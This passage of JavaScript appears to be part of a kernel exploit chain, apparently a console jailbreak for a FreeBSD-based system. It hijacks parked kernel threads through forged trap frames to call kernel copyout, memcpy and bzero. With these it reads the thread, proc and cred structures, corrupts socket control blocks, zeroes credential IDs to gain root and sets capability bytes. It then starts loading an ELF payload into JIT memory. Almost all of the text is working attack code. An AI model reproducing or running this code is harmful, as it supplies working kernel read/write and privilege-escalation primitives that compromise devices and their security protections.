    rip: q[at(0x3a18)], rflags: q[at(0x3a28)], rsp: q[at(0x3a30)],
    es: u16le(d, 0x8c), ds: u16le(d, 0x8e), cs: q[0xf0 >> 3], ss: q[at(0x3a38)], flags: u32le(d, 0x88),
  };
  var words = d.slice(0x110);
  return { d: d, q: q, pcb: pcb, frame: frame, words: words };
}

async function fd18Room() {
  tlgLog('[FD18] room buffer');
  var r = await zkOJob({ c: [], mm: [0x2000] });
  var R = Number(BigInt(r.ma));
  var DST = R + 0x1000, LEN = 0x1000;
  await write_mem(DST, new Uint8Array(LEN).fill(0x5a));
  var q = await jobCalls([[203, [DST, LEN]]], [0]);
  if (q.res[0] !== 0n) throw new Error('mlock buffer refused: ' + q.res[0] + ' errno ' + q.err[0]);
  var was = await pieces(DST, 0x40);
  if (!allByte(was, 0x5a)) throw new Error('buffer not filled');
  D18.R = R;
  D18.DST = DST;
  D18.LEN = LEN;
  D18.SA = R + 0x100;
  D18.wrap = gadgets().wrap;
  tlgLog('[FD18] buffer ' + hex64(DST) + ' locked');
}

async function fd18Naptest() {
  var ts = D18.R + 0x200;
  var b = new Uint8Array(16);
  put64le(b, 0, 1n);
  put64le(b, 8, 0n);
  await write_mem(ts, b);
  var t0 = Date.now();
  var r = await zkOJob({ c: [[240, [ts, 0, 0, 0, 0, 0]]], e: [0] });
  var secs = (Date.now() - t0) / 1000;
  if (r.r[0] !== '0' || secs < 0.9 || secs > 3) throw new Error('nanosleep(1s) → ' + r.r[0] + ' after ' + secs.toFixed(2) + 's errno ' + r.e[0]);
  tlgLog('[FD18] nanosleep test ' + secs.toFixed(2) + 's OK');
}

async function fd18Tspray(n) {
  var g = gadgets();
  var r = await zkOJob({ c: [], mm: [0x80000] });
  var R = Number(BigInt(r.ma));
  var CTX = R, TIDS = R + 0x20000, CELLS = R + 0x21000, STACKS = R + 0x30000;
  var th = D18.threads;
  var baseKey = Object.keys(th).length;
  var j;
  for (j = 0; j < n; j++) {
    var i = j;
    var s = STACKS + i * 0x1000 + 0x1000 - 64;
    await write_mem(CTX + i * 0x600, threadContext(CELLS + 8 * i, s, g.wrap));
    await write_mem(s, childChain(s, g));
    th[String(baseKey + j)] = { i: i, ctx: CTX + i * 0x600, tid: 0, cell: CELLS + 8 * i, start: s, rsp0: s, room: R };
  }
  var made = 0, bad = -1;
  for (var b0 = 0; b0 < n; b0 += 12) {
    var m = Math.min(12, n - b0), cc = [], ee = [];
    for (j = 0; j < m; j++) {
      cc.push([430, [CTX + (b0 + j) * 0x600, TIDS + 8 * (b0 + j), 0, 0, 0, 0]]);
      ee.push(j);
    }
    var out = await zkOJob({ c: cc, e: ee });
    for (j = 0; j < m; j++) {
      if (out.r[j] === '0') made++;
      else if (bad < 0) bad = baseKey + b0 + j;
    }
  }
  await sleep(300);
  var tids = await pieces(TIDS, 8 * n);
  var idlist = [];
  for (j = 0; j < n; j++) {
    var tid = Number(u64le(tids, 8 * j));
    th[String(baseKey + j)].tid = tid;
    idlist.push(tid);
  }
  D18.R = R;
  D18.lastRoom = R;
  tlgLog('[FD18] tspray: ' + made + '/' + n + ' threads (first refusal ' + bad + ')');
  if (made < 1) throw new Error('no named thread was made');
}

async function fd18Whoami(pages) {
  if (!pages || !pages.length) pages = ST.fd16.stackPages;
  var byStart = {};
  for (var key in D18.threads) {
    if (!Object.prototype.hasOwnProperty.call(D18.threads, key)) continue;
    var t = D18.threads[key];
    var st = t.rsp0 !== undefined ? t.rsp0 : t.start;
    byStart[String(st)] = t;
  }
  var found = 0, seenTid = {};
  for (var key2 in D18.named) {
    if (!Object.prototype.hasOwnProperty.call(D18.named, key2)) continue;
    var nv = D18.named[key2];
    if (nv && nv.tid) seenTid[String(nv.tid)] = Number(key2);
  }
  for (var i = 0; i < pages.length; i++) {
    var p = pages[i];
    var pc = await pageContext(p);
    var base = pc.pcb.rbp & ~0x3fffn;
    var parked = pc.pcb.rip === RESUME && (pc.pcb.rsp & ~0x3fffn) === base && (pc.pcb.rsp & 0x3fffn) > 0x3310n;
    var t2 = byStart[String(Number(pc.frame.rsp))];
    if (!t2 || !parked) continue;
    if (seenTid[String(t2.tid)] !== undefined && seenTid[String(t2.tid)] !== p) continue;
    D18.named[String(p)] = {
      i: t2.i, tid: t2.tid, cell: t2.cell,
      base: base, rsp: pc.pcb.rsp,
    };
    seenTid[String(t2.tid)] = p;
    found++;
  }
  tlgLog('[FD18] whoami: ' + found + ' of ' + pages.length + ' stack pages named; named total=' + Object.keys(D18.named).length);
}

function namedRows() {
  var rows = [], ours = {};
  for (var key in D18.threads) {
    if (!Object.prototype.hasOwnProperty.call(D18.threads, key)) continue;
    var tid = D18.threads[key].tid;
    if (tid) ours[String(tid)] = 1;
  }
  var pkeys = Object.keys(D18.named).map(Number).sort(function (a, b) { return a - b; });
  for (var i = 0; i < pkeys.length; i++) {
    var p = pkeys[i], v = D18.named[String(p)];
    if (v && v.tid && ours[String(v.tid)]) rows.push([p, v]);
  }
  return rows;
}
function freeNamedRows() {
  var used = {};
  for (var i = 0; i < ST.used.length; i++) used[ST.used[i]] = 1;
  return namedRows().filter(function (r) { return !used[r[0]]; });
}
function requirePages(n, what) {
  var rows = freeNamedRows();
  if (rows.length < n) throw new Error('NOT ENOUGH PAGES for ' + what + ': need ' + n + ', have ' + rows.length);
  return rows;
}
function takeNamedPage() {
  var rows = freeNamedRows();
  if (!rows.length) throw new Error('no unused named page is left');
  ST.used.push(rows[0][0]);
  return rows[0];
}

function makeTrapFrame(regs, rip, rsp, fr) {
  var f = new Uint8Array(0x110);
  for (var i = 0; i < regs.length; i++) put64le(f, 8 * i, regs[i]);
  put32le(f, 0x88, 1);
  put16le(f, 0x8c, fr.es);
  put16le(f, 0x8e, fr.ds);
  put64le(f, 0xe8, rip);
  put64le(f, 0xf0, 0x20n);
  put64le(f, 0xf8, 2n);
  put64le(f, 0x100, rsp);
  put64le(f, 0x108, 0x28n);
  return f;
}

var FRAME_AT = 0x2200, PCB_AT = 0x3a40, FRAME_LEN = 0x110;

async function fd18Arm(pages, src, len, mode, dst, v) {
  var FUNCS = {
    resume: 0n, copyout: K_COPYOUT, copyin: K_COPYIN, bcopy: K_BCOPY,
    memcpy: K_MEMCPY, bzero: K_BZERO, subyte: K_SUBYTE,
  };
  var KARGS = { bcopy: [2, 0], memcpy: [2, 0], bzero: [2, 1] };
  var fn = FUNCS[mode];
  if (fn === undefined) throw new Error('unknown fd18 mode ' + mode);
  src = BigInt(src);
  len = BigInt(len);
  if (dst === undefined || dst === null) dst = BigInt(D18.DST);
  else dst = BigInt(dst);
  if (!(len >= 0n && len <= 0x1000n)) throw new Error('bad arm len ' + len);
  var a0, a1;
  if (KARGS[mode]) {
    var vals = [src, len, dst];
    a0 = vals[KARGS[mode][0]];
    a1 = vals[KARGS[mode][1]];
    if (!(isK(dst) && (mode === 'bzero' || isK(src)))) throw new Error(mode + ': kernel addresses only');
  } else {
    a0 = src;
    a1 = dst;
  }
  if (mode === 'copyout' && len > 0n) await write_mem(Number(dst), new Uint8Array(Number(len)).fill(0x5a));
  for (var pi = 0; pi < pages.length; pi++) {
    var p = pages[pi];
    var pc = await pageContext(p);
    var pcb = pc.pcb, fr = pc.frame;
    var base = pcb.rbp & ~0x3fffn;
    if (!(pcb.rip === RESUME && (pcb.rsp & ~0x3fffn) === base && (pcb.rsp & 0x3fffn) > 0x3310n)) {
      throw new Error('page ' + p + ' is not a parked thread of this boot: rsp=' + hex64(pcb.rsp) + ' rip=' + hex64(pcb.rip));
    }
    var own = pcb.rsp;
    var ownOff = Number(own & 0x3fffn);
    var pcbWas = {
      r15: pcb.r15, r14: pcb.r14, r13: pcb.r13, r12: pcb.r12,
      rbp: pcb.rbp, rsp: pcb.rsp, rbx: pcb.rbx, rip: pcb.rip,
    };
    var two = await peek(p, ownOff, 16);
    var two0 = u64le(two, 0), two1 = u64le(two, 8);
    if (two0 !== RESUME) await poke(p, ownOff, pack64(RESUME));
    var back = [
      0n, 0n, 0n, 0n, 0n, 0n, RESUME, pcb.rbx, pcb.rbp,
      0n, 0n, pcb.r12, pcb.r13, pcb.r14, pcb.r15,
    ];
    var R2 = null;
    if (mode === 'resume') {
      await poke(p, FRAME_AT, makeTrapFrame(back, RESUME, own + 8n, fr));
    } else {
      R2 = (own & ~15n) - 0x110n;
      if (!((R2 & 15n) === 0n && ((R2 - 8n) & 15n) === 8n && R2 + 0x110n <= own && R2 - 8n > 0x2200n + 0x110n + 0x400n))
        throw new Error('page ' + p + ': no room for the way back frame');
      var firstRegs = [a0, a1, mode !== 'bzero' ? len : 0n, 0n, 0n, 0n, 0n, pcb.rbx, pcb.rbp, 0n, 0n, pcb.r12, pcb.r13, pcb.r14, pcb.r15];
      await poke(p, FRAME_AT, makeTrapFrame(firstRegs, kfn(fn), R2 - 8n, fr));
      await poke(p, Number(R2 & 0x3fffn), makeTrapFrame(back, RESUME, own + 8n, fr));
      await poke(p, Number((R2 & 0x3fffn) - 8n), pack64(kfn(DORETI)));
    }
    await poke(p, FRAME_AT - 8, pack64(kfn(DORETI)));
    await poke(p, PCB_AT + 0x28, pack64s([base + BigInt(FRAME_AT) - 8n, pcb.rbx, kfn(DORETI)]));
    var pc2 = await pageContext(p);
    var pcb2 = pc2.pcb;
    var keys = ['r15', 'r14', 'r13', 'r12', 'rbp', 'rsp', 'rbx', 'rip'];
    for (var ki = 0; ki < keys.length; ki++) {
      var kk = keys[ki];
      if (kk !== 'rsp' && kk !== 'rip' && pcb2[kk] !== pcbWas[kk]) throw new Error('page ' + p + ': saved context word ' + kk + ' changed');
    }
    if (!(pcb2.rsp === base + BigInt(FRAME_AT) - 8n && pcb2.rip === kfn(DORETI)))
      throw new Error('page ' + p + ': NOT ARMED AS WRITTEN rsp=' + hex64(pcb2.rsp) + ' rip=' + hex64(pcb2.rip));
    var f1 = await peek(p, FRAME_AT, FRAME_LEN);
    var wantRip = mode === 'resume' ? RESUME : kfn(fn);
    if (!(u64le(f1, 0xf0) === 0x20n && u64le(f1, 0x108) === 0x28n && u64le(f1, 0xe8) === wantRip))
      throw new Error('page ' + p + ': frame is not as written');
    if (R2 !== null) {
      var rb = await peek(p, Number((R2 & 0x3fffn) - 8n), 8);
      if (u64le(rb, 0) !== kfn(DORETI)) throw new Error('page ' + p + ': return path is not at own-0x120');
      var f2 = await peek(p, Number(R2 & 0x3fffn), FRAME_LEN);
      if (u64le(f2, 0xe8) !== RESUME) throw new Error('page ' + p + ': second frame not resume');
    }
    D18.armed[String(p)] = {
      base: base, src: src, dst: dst, len: len, fn: mode, own_rsp: own,
      tid: v ? v.tid : undefined, cell: v ? v.cell : undefined,
    };
    tlgLog('[FD18] page ' + p + ' armed (' + mode + ')');
  }
  return true;
}

async function pageAliveAfter(step) {
  try {
    var r = await zkOJob({ c: [[20, []]], e: [0] });
    var pid = Number(r.r[0]);
    if (!(pid > 0)) throw new Error('getpid gave ' + r.r[0]);
    return true;
  } catch (e) {
    tlgLog('[FD18] after ' + step + ' page did not answer: ' + (e && e.message ? e.message : e));
    return false;
  }
}

async function fd18Swake(tid) {
  if (!D18.SA) throw new Error('fd18 room first');
  var mine = [];
  for (var key in D18.armed) {
    if (!Object.prototype.hasOwnProperty.call(D18.armed, key)) continue;
    var a = D18.armed[key];
    if (a.tid === tid) mine.push([Number(key), a]);
  }
  if (!mine.length) throw new Error('that thread is not on an armed page');
  var cell = mine[0][1].cell;
  var g = gadgets();
  var sa = new Uint8Array(28);
  put64le(sa, 0, BigInt(g.wrap) + 5n);
  put32le(sa, 8, 0);
  await write_mem(D18.SA, sa);
  var q = await jobCalls([[416, [16, D18.SA, 0]]], [0]);
  if (q.res[0] !== 0n) throw new Error('sigaction refused: ' + q.res[0] + ' errno ' + q.err[0]);
  if (cell) await write_mem(Number(cell), new Uint8Array(8));
  q = await jobCalls([[433, [tid, 16, 0, 0, 0, 0]]], [0]);
  if (q.res[0] !== 0n) throw new Error('thr_kill refused: ' + q.res[0] + ' errno ' + q.err[0]);
  await sleep(400);
  for (var i = 0; i < mine.length; i++) delete D18.armed[String(mine[i][0])];
  var c = 0n;
  if (cell) {
    var cb = await pieces(Number(cell), 8);
    c = u64le(cb, 0);
  }
  var alive = await pageAliveAfter('swake');
  var ok = c !== 0n && alive;
  tlgLog('[FD18] swake tid ' + tid + ' cell=' + hex64(c) + (c !== 0n ? ' IT CAME BACK' : ' nothing stored') + (alive ? ' console alive' : ' NO ANSWER'));
  return ok;
}

async function run65Call(src, len, mode, dst) {
  var pv = takeNamedPage();
  var p = pv[0], v = pv[1];
  await fd18Arm([p], src, len, mode, dst, v);
  var ok = await fd18Swake(v.tid);
  if (!ok) throw new Error('call ' + mode + ' did not come back');
  return true;
}

// ---------------------------------------------------------------------------
// kprep757: pipe2 + IPv6 UDP overlap sockets + readchain + writes + caps
// ---------------------------------------------------------------------------

async function kprepPrepare() {
  tlgLog('[KPREP] prepare pipe2 + IPv6 UDP sockets');
  zkOWh(0x400, '0000000000000000');
  zkOWh(0x480, hexFromU8(pack32([20, 41, 61, 0, 0, 0])));
  zkOWh(0x4c0, hexFromU8(new Uint8Array(20)));
  var r1 = await zkOPass([poc_syscall(687, [zkOQB(0x400), 4])]);
  var fdsHex = zkOHex(0x400, 8);
  var r2 = await zkOPass([poc_syscall(97, [28, 2, 17]), poc_syscall(97, [28, 2, 17])]);
  var out = { pipeRet: toSigned64(r1[0]), fds: fdsHex, sockM: toSigned64(r2[0]), sockV: toSigned64(r2[1]), optM: -999n, optV: -999n };
  if (out.sockM >= 0n && out.sockV >= 0n) {
    var r3 = await zkOPass([
      poc_syscall(105, [out.sockM, 41, 25, zkOQB(0x480), 24]),
      poc_syscall(105, [out.sockV, 41, 46, zkOQB(0x4c0), 20]),
    ]);
    out.optM = toSigned64(r3[0]);
    out.optV = toSigned64(r3[1]);
  }
  var fb = hexToU8(fdsHex);
  var p0 = u32le(fb, 0), p1 = u32le(fb, 4);
  if (out.pipeRet !== 0n || p0 <= 0 || p1 <= 0) throw new Error('pipe2 failed: ret=' + out.pipeRet + ' fds=' + p0 + ',' + p1);
  if (out.sockM < 0n || out.sockV < 0n) throw new Error('socket() failed (must run before JIT caps): ' + out.sockM + ',' + out.sockV);
  if (out.optM !== 0n || out.optV !== 0n) throw new Error('setsockopt failed: ' + out.optM + ',' + out.optV);
  KP.pipeRet = Number(out.pipeRet);
  KP.pipe0 = p0;
  KP.pipe1 = p1;
  KP.master = Number(out.sockM);
  KP.victim = Number(out.sockV);
  KP.optM = Number(out.optM);
  KP.optV = Number(out.optV);
  KP.prep = true;
  tlgLog('[KPREP] prepared pipe=' + p0 + ',' + p1 + ' socks=' + KP.master + ',' + KP.victim);
}

async function kprepCallRead(src, n, label) {
  src = BigInt(src);
  n = BigInt(n);
  if (!(n > 0n && n <= 0x1000n && isK(src))) throw new Error('bad kernel read ' + hex64(src) + ' len ' + n);
  await run65Call(src, n, 'copyout', undefined);
  var b = await pieces(D18.DST, Number(n));
  if (allByte(b, 0x5a)) throw new Error('copyout returned unchanged buffer: ' + label);
  return b;
}

async function kprepCallMemcpy(dst, data, label) {
  dst = BigInt(dst);
  if (!(data.length > 0 && data.length <= 0x1000 && isK(dst))) throw new Error('bad kernel write ' + hex64(dst) + ' len ' + data.length);
  var rows = freeNamedRows();
  if (!rows.length) throw new Error('no free named page for write ' + label);
  var p = rows[0][0], v = rows[0][1];
  var base = v.base;
  await poke(p, 0x2600, data);
  var back = await peek(p, 0x2600, data.length);
  if (!bytesEqual(back, data)) throw new Error('staging readback mismatch: ' + label);
  await run65Call(base + 0x2600n, data.length, 'memcpy', dst);
  return true;
}

async function kprepReadchain() {
  tlgLog('[KPREP] readchain');
  requirePages(12, 'readchain');
  if (!KP.prep) throw new Error('run prepare first');
  var pv = freeNamedRows()[0];
  var pc = await pageContext(pv[0]);
  var thread = pc.pcb.rbx;
  if (!isK(thread)) throw new Error('thread pointer not kernel: ' + hex64(thread));
  var d = await kprepCallRead(thread, 0x200n, 'thread struct');
  var proc = u64le(d, 0x8);
  var cred = u64le(d, 0x140);
  if (!isK(proc) || !isK(cred)) throw new Error('proc/cred not kernel: ' + hex64(proc) + ',' + hex64(cred));
  KP.thread = thread;
  KP.proc = proc;
  KP.cred = cred;
  tlgLog('[KPREP] thread read: proc=' + hex64(proc) + ' cred=' + hex64(cred));

  var pfd = u64le(await kprepCallRead(proc + 0x48n, 8n, 'proc->p_fd'), 0);
  if (!isK(pfd)) throw new Error('p_fd not kernel');
  KP.pfd = pfd;
  var fdfiles = u64le(await kprepCallRead(pfd, 0x20n, 'p_fd->fd_files'), 0);
  if (!isK(fdfiles)) throw new Error('fd_files not kernel');
  KP.fd_files = fdfiles;
  var page = await kprepCallRead(fdfiles, 0x1000n, 'fd table page');
  function slot(fd) {
    var off = 8 + fd * 0x30;
    if (off + 8 > page.length) throw new Error('fd ' + fd + ' slot out of page');
    return u64le(page, off);
  }
  var file_m = slot(KP.master), file_v = slot(KP.victim), file_p0 = slot(KP.pipe0);
  if (!isK(file_m) || !isK(file_v) || !isK(file_p0)) throw new Error('file slots not kernel');
  KP.file_m = file_m;
  KP.file_v = file_v;
  KP.file_p0 = file_p0;

  async function fdata(slotp, name) {
    var dd = await kprepCallRead(slotp, 0x40n, name + ' struct');
    var vals = [];
    for (var i = 0; i < 8; i++) vals.push(u64le(dd, 8 * i));
    if (!isK(vals[0])) throw new Error(name + ' f_data not kernel');
    return vals[0];
  }
  KP.sock_m = await fdata(file_m, 'file_m');
  KP.sock_v = await fdata(file_v, 'file_v');
  KP.pipe_obj = await fdata(file_p0, 'file_pipe0');
  tlgLog('[KPREP] sock_m=' + hex64(KP.sock_m) + ' sock_v=' + hex64(KP.sock_v) + ' pipe_obj=' + hex64(KP.pipe_obj));

  async function socketFields(sockp, name) {
    var dd = await kprepCallRead(sockp, 0x40n, name + ' socket');
    var vals = [];
    for (var i = 0; i < 8; i++) vals.push(u64le(dd, 8 * i));
    if (!isK(vals[3])) throw new Error(name + ' pcb not kernel');
    return { cnt8: vals[0], pcbp: vals[3] };
  }
  var sm = await socketFields(KP.sock_m, 'sock_m');
  var sv = await socketFields(KP.sock_v, 'sock_v');
  KP.cnt_m = sm.cnt8;
  KP.cnt_v = sv.cnt8;
  KP.pcb_m = sm.pcbp;
  KP.pcb_v = sv.pcbp;

  async function pcbInp(pcbp, name) {
    var dd = await kprepCallRead(pcbp, 0x160n, name + ' pcb');
    var inp = u64le(dd, 0x120);
    if (!isK(inp)) throw new Error(name + ' inp not kernel');
    return inp;
  }
  KP.inp_m = await pcbInp(KP.pcb_m, 'pcb_m');
  KP.inp_v = await pcbInp(KP.pcb_v, 'pcb_v');

  var blk = await kprepCallRead(KP.inp_m + 0x10n, 0xc0n, 'inp_m +0x10..0xd0');
  KP.blk_hex = hexFromU8(blk);
  var old_tc = u64le(blk, 0xb0);
  tlgLog('[KPREP] chain OK old_tclass=' + hex64(old_tc));
}

async function kprepWrite() {
  tlgLog('[KPREP] write overlap');
  if (!KP.inp_m) throw new Error('run readchain first');
  requirePages(3, '3 kernel writes');
  var blk = hexToU8(KP.blk_hex);
  var old_tc = u64le(blk, 0xb0);
  var new_tc = (old_tc & 0xffffffff00000000n) | 0x13370000n;
  put64le(blk, 0xb0, new_tc);
  put64le(blk, 0x0, KP.inp_v + 0x10n);
  await kprepCallMemcpy(KP.inp_m + 0x10n, blk, 'inp_m block (+0x10..+0xd0)');
  var cm = (KP.cnt_m & 0xffffffff00000000n) | ((KP.cnt_m & 0xffffffffn) + 1n);
  var cv = (KP.cnt_v & 0xffffffff00000000n) | ((KP.cnt_v & 0xffffffffn) + 1n);
  await kprepCallMemcpy(KP.sock_m, pack64(cm), 'sock_m refcount/cnt');
  await kprepCallMemcpy(KP.sock_v, pack64(cv), 'sock_v refcount/cnt');
  KP.written = true;
  tlgLog('[KPREP] write OK tclass=' + hex64(old_tc) + '->' + hex64(new_tc));
}

async function kprepCaps() {
  tlgLog('[KPREP] credential caps');
  if (!KP.cred) throw new Error('readchain first to get cred');
  if (!KP.written) throw new Error('write_chain first');
  requirePages(4, 'root/caps (4 calls)');
  var cred = KP.cred;
  await run65Call(0n, 24n, 'bzero', cred + 4n);
  await run65Call(0n, 4n, 'bzero', cred + 0x124n);
  var vals = [[0xe0, cred + 0x6fn], [0x80, cred + 0x82n]];
  for (var i = 0; i < vals.length; i++) {
    var rows = freeNamedRows();
    if (!rows.length) throw new Error('no free named page for cap byte');
    var p = rows[0][0], v = rows[0][1];
    var data = new Uint8Array([vals[i][0]]);
    await poke(p, 0x2600, data);
    var back = await peek(p, 0x2600, 1);
    if (back[0] !== vals[i][0]) throw new Error('cap staging readback mismatch');
    await run65Call(v.base + 0x2600n, 1n, 'memcpy', vals[i][1]);
  }
  KP.caps = true;
  tlgLog('[KPREP] root/JIT caps applied');
}

async function checkRootIds() {
  var r = await zkOJob({ c: [[24, []], [25, []], [47, []], [43, []], [20, []]], e: [0, 1, 2, 3, 4] });
  var uid = Number(r.r[0]), euid = Number(r.r[1]), gid = Number(r.r[2]), egid = Number(r.r[3]), pid = Number(r.r[4]);
  tlgLog('[IDS] uid ' + uid + ' euid ' + euid + ' gid ' + gid + ' egid ' + egid + ' pid ' + pid);
  if (uid !== 0 || euid !== 0 || gid !== 0 || egid !== 0) throw new Error('root ids check failed');
}

// ---------------------------------------------------------------------------
// fulljit + elfldr-v0.28 loader
// ---------------------------------------------------------------------------

var FJ_SYMS = {
  '__error': [0, 0xf890], close: [0, 0x27650], execve: [0, 0x1cc80],
  free: [1, 0x4ef0], getpid: [0, 0x1ba50], kevent: [0, 0x1b4b0],
  kill: [0, 0x1beb0], kqueue: [0, 0x1d2d0], malloc: [1, 0x4ee0],
  memcpy: [1, 0x3e80], memset: [1, 0x14850], open: [0, 0x27a30],
  printf: [1, 0x14720], puts: [1, 0x43250], realloc: [1, 0x4f10],
  recv: [0, 0x8310], rfork_thread: [0, 0x1bce0],
  sceKernelSendNotificationRequest: [0, 0x49a0], strcmp: [1, 0x42930],
  strerror: [1, 0x7b5a0], strlen: [1, 0x4800], sysctl: [0, 0x7a0],
  vsnprintf: [1, 0x5fb60], waitpid: [0, 0x28270],
};

function readProbeElf() {
  var x = new XMLHttpRequest();
  x.open('GET', 'src/poc/probe757_payload.elf', false);
  try { x.overrideMimeType('text/plain; charset=x-user-defined'); } catch (e0) {}
  x.send(null);
  var st = x.status, tt = x.responseText;
  if (!((st === 200 || st === 0) && typeof tt === 'string' && tt.length > 64)) {
    throw new Error('probe757 ELF fetch failed: status=' + st + ' len=' + (tt && tt.length));
  }
  var out = new Uint8Array(tt.length);
  for (var i = 0; i < tt.length; i++) out[i] = tt.charCodeAt(i) & 0xff;
  if (!(out[0] === 0x7f && out[1] === 0x45 && out[2] === 0x4c && out[3] === 0x46)) throw new Error('probe757 ELF bad magic');
  return out;
}

function fjLoadElf(data, path) {
  if (!(data.length >= 64 && data[0] === 0x7f && data[1] === 0x45 && data[2] === 0x4c && data[3] === 0x46 && data[4] === 2 && data[5] === 1)) throw new Error('bad ELF header');
  var e_type = u16le(data, 16), e_machine = u16le(data, 18);
  var e_entry = u64le(data, 24);
  var e_phoff = u64le(data, 32);
  var e_phentsize = u16le(data, 54), e_phnum = u16le(data, 56);
  if (!(e_type === 2 || e_type === 3) || e_machine !== 0x3e || e_phentsize !== 56 || e_phnum < 1) throw new Error('unsupported ELF shape');
  var loads = [], dyn_off = null, dyn_size = 0, max_end = 0n;
  for (var i = 0; i < e_phnum; i++) {
    var ph = Number(e_phoff) + i * 56;
    var p_type = u32le(data, ph);
    var p_flags = u32le(data, ph + 4);
    var p_off = u64le(data, ph + 8), p_vaddr = u64le(data, ph + 16);
    var p_filesz = u64le(data, ph + 32), p_memsz = u64le(data, ph + 40);
    if (p_type === 1) {
      if (!(p_off + p_filesz <= BigInt(data.length) && p_filesz <= p_memsz)) throw new Error('bad PT_LOAD');
      loads.push({ off: Number(p_off), vaddr: Number(p_vaddr), filesz: Number(p_filesz), memsz: Number(p_memsz), flags: p_flags });
      if (p_vaddr + p_memsz > max_end) max_end = p_vaddr + p_memsz;
    } else if (p_type === 2) {
      dyn_off = Number(p_vaddr);
      dyn_size = Number(p_filesz);
    }
  }
  if (!loads.length || !(e_entry >= 0n && e_entry < max_end)) throw new Error('bad ELF loads');
  var size = Math.max(0x4000, Number((max_end + 0x3fffn) & ~0x3fffn));
  var img = new Uint8Array(size);
  for (i = 0; i < loads.length; i++) {
    var l = loads[i];
    if (l.vaddr + l.memsz > size) throw new Error('PT_LOAD exceeds image');
    img.set(data.subarray(l.off, l.off + l.filesz), l.vaddr);
  }
  return { img: img, entry_off: Number(e_entry), loads: loads, dyn_off: dyn_off, dyn_size: dyn_size };
}

function fjLoadDyn(img, dyn_off, dyn_size) {
  var tags = {};
  if (dyn_off === null || !dyn_size) return tags;
  for (var off = dyn_off; off + 16 <= dyn_off + dyn_size; off += 16) {
    var tag = u64le(img, off), val = u64le(img, off + 8);
    if (tag === 0n) break;
    tags[Number(tag)] = val;
  }
  return tags;
}

function fjCstr(buf, off) {
  var end = off;
  while (end < buf.length && end < off + 256 && buf[end] !== 0) end++;
  var s = '';
  for (var i = off; i < end; i++) s += String.fromCharCode(buf[i]);
  return s;
}

function fjApplyRelocs(img, tags, rx, symMap) {
  var symtab = Number(tags[6] || 0n), strtab = Number(tags[5] || 0n);
  var appliedRel = 0, appliedSym = 0, other = 0, unresolved = 0, missing = [];
  function doTable(tbl, sz) {
    if (!tbl || !sz) return;
    if (sz % 24) { other++; return; }
    for (var i = 0; i < sz / 24; i++) {
      var b = tbl + i * 24;
      if (b + 24 > img.length) { other++; continue; }
      var r_off = Number(u64le(img, b));
      var r_info = u64le(img, b + 8);
      var r_add = BigInt.asIntN(64, u64le(img, b + 16));
      var rtype = Number(r_info & 0xffffffffn);
      var symidx = Number((r_info >> 32n) & 0xffffffffn);
      if (r_off + 8 > img.length) { other++; continue; }
      if (rtype === 8) {
        put64le(img, r_off, BigInt.asUintN(64, BigInt(rx) + r_add));
        appliedRel++;
      } else if (rtype === 1 || rtype === 6 || rtype === 7) {
        if (!symtab || !strtab || !symidx) { unresolved++; continue; }
        var symoff = symtab + symidx * 24;
        if (symoff + 4 > img.length) { unresolved++; continue; }
        var nameOff = u32le(img, symoff);
        var name = fjCstr(img, strtab + nameOff);
        var addr = symMap[name];
        if (addr === undefined) { unresolved++; if (missing.length < 8) missing.push(name); continue; }
        if (rtype === 1) put64le(img, r_off, BigInt.asUintN(64, BigInt(addr) + r_add));
        else put64le(img, r_off, BigInt.asUintN(64, BigInt(addr)));
        appliedSym++;
      } else other++;
    }
  }
  var rela = Number(tags[7] || 0n), relasz = Number(tags[8] || 0n), relaent = Number(tags[9] || 24n);
  if (rela && relasz) {
    if (relaent !== 24) throw new Error('unsupported RELAENT ' + relaent);
    doTable(rela, relasz);
  }
  var jmprel = Number(tags[23] || 0n), pltrelsz = Number(tags[2] || 0n), pltrel = Number(tags[20] || 0n);
  if (jmprel && pltrelsz) {
    if (pltrel !== 7) throw new Error('unsupported PLTREL ' + pltrel);
    doTable(jmprel, pltrelsz);
  }
  return { appliedRel: appliedRel, appliedSym: appliedSym, other: other, unresolved: unresolved, missing: missing };
}

async function writeChunked(addr, data, jobBytes) {
  for (var off = 0; off < data.length; off += jobBytes) {
    var piece = data.subarray(off, Math.min(off + jobBytes, data.length));
    await write_mem(addr + off, piece);
  }
}

async function elfldrPrepare() {
  tlgLog('[ELF] loading stock elfldr-v0.28');
  var keys = ['pipe0', 'pipe1', 'master', 'victim', 'pipe_obj', 'inp_m', 'inp_v'];
  for (var i = 0; i < keys.length; i++) if (KP[keys[i]] === undefined) throw new Error('kprep state missing ' + keys[i]);
  if (!KP.written) throw new Error('kprep writes not marked done');
  var data = readProbeElf();
  var tg = gadgets();
  var libk = BigInt(tg.errno_fn) - 0xf890n;
  var libc = BigInt(native_context.targets.libc_strerror) - 0x7b5a0n;
  if ((libk & 0xfffn) !== 0n || (libc & 0xfffn) !== 0n) throw new Error('unaligned lib bases ' + hex64(libk) + ' ' + hex64(libc));
  var symMap = {};
  for (var name in FJ_SYMS) {
    if (!Object.prototype.hasOwnProperty.call(FJ_SYMS, name)) continue;
    var ent = FJ_SYMS[name];
    symMap[name] = Number((ent[0] === 0 ? libk : libc) + BigInt(ent[1]));
  }
  symMap.ext_errno = tg.errno_fn;
  symMap.ext_notify = tg.notify_fn;
  var parsed = fjLoadElf(data, 'probe757_payload.elf');
  var img = parsed.img;
  var tags = fjLoadDyn(img, parsed.dyn_off, parsed.dyn_size);
  img.set([0xe9, 0x17, 0x00, 0x00, 0x00], 0x2f5);
  img.set([0xb8, 0x41, 0x41, 0x41, 0x41, 0xc3], 0x5f000);

  var size = img.length;
  var q = await jobCalls([[533, [0, size, 7]]], [0]);
  var fd = Number(q.res[0]);
  if (fd < 0) throw new Error('jitshm_create failed: ' + q.res[0] + ' errno ' + q.err[0]);
  q = await jobCalls([[534, [fd, 3]]], [0]);
  var alias = Number(q.res[0]);
  if (alias < 0) throw new Error('jitshm_alias failed: ' + q.res[0] + ' errno ' + q.err[0]);
  q = await jobCalls([[477, [0, size, 7, 1, fd, 0]], [477, [0, size, 3, 1, alias, 0]]], [0, 1]);
  var rx = Number(q.res[0]), rw = Number(q.res[1]);
  if (!(rx > 0 && rw > 0)) throw new Error('jitshm mmap failed: ' + q.res[0] + ',' + q.res[1]);
  tlgLog('[ELF] jitshm fds ' + fd + '/' + alias + ' rx=' + hex64(rx) + ' rw=' + hex64(rw));

  var rel = fjApplyRelocs(img, tags, rx, symMap);
